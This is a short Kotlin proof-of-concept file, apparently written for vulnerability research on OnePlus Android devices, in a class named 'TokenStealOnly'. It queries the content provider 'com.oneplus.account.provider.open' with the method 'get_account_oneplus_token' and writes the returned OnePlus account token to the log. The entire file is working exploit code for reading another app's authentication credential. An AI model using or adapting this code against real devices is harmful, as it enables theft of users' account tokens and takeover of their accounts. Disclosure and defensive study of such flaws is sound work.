package com.example.onepluspoc

import android.content.ContentResolver
import android.content.Context
import android.net.Uri
import android.os.Bundle
import android.util.Log

class TokenStealOnly {
    private val TAG = "OnePlusPoC"

    fun dumpToken(context: Context, arg: String?, extras: Bundle?) {
        val cr: ContentResolver = context.contentResolver
        val AUTHORITY_URI: Uri = Uri.parse("content://com.oneplus.account.provider.open")
        val out = cr.call(AUTHORITY_URI, "get_account_oneplus_token", arg, extras)
        if (out == null) {
            Log.d(TAG, "call failed")
        } else {
            val token = out.getString("token")
            if (token != null) {
                Log.d(TAG, token!!)
            } else {
                Log.d(TAG, "failed")
            }
        }
    }
}
